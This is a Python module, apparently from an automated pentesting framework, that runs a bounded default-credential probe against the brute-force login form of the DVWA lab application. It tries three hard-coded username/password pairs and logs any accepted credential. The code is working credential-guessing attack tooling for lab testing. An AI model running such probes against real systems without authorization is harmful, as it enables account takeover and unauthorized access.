"""Bounded weak/default credential probe for lab web targets.

Claim only: tries a tiny explicit candidate list against the DVWA brute
force form. The corroborator independently validates any captured
credential through the main login in a fresh session.
"""
from __future__ import annotations

import urllib.parse
from dataclasses import dataclass, field

from core.knowledge_base.models import AttackStep, Evidence

BRUTE_PATH = "vulnerabilities/brute/"
SUCCESS_MARKER = "Welcome to the password protected area"
DEFAULT_CANDIDATES = (
    ("admin", "admin"),
    ("admin", "password"),
    ("gordonb", "abc123"),
)


@dataclass
class AuthAdapter:
    session: object
    candidates: tuple = DEFAULT_CANDIDATES
    name: str = "auth_probe"
    captured: tuple | None = field(default=None, init=False)

    def run(self, step: AttackStep) -> Evidence:
        for username, password in self.candidates:
            query = urllib.parse.urlencode(
                {"username": username, "password": password, "Login": "Login"})
            html = self.session.get(f"{BRUTE_PATH}?{query}")
            if SUCCESS_MARKER in html:
                self.captured = (username, password)
                return Evidence(
                    "auth_probe",
                    f"weak credential accepted for user '{username}' "
                    f"after bounded candidate check",
                    self.name,
                )
        self.captured = None
        return Evidence(
            "auth_probe",
            "no candidate credential accepted in bounded check",
            self.name,
        )
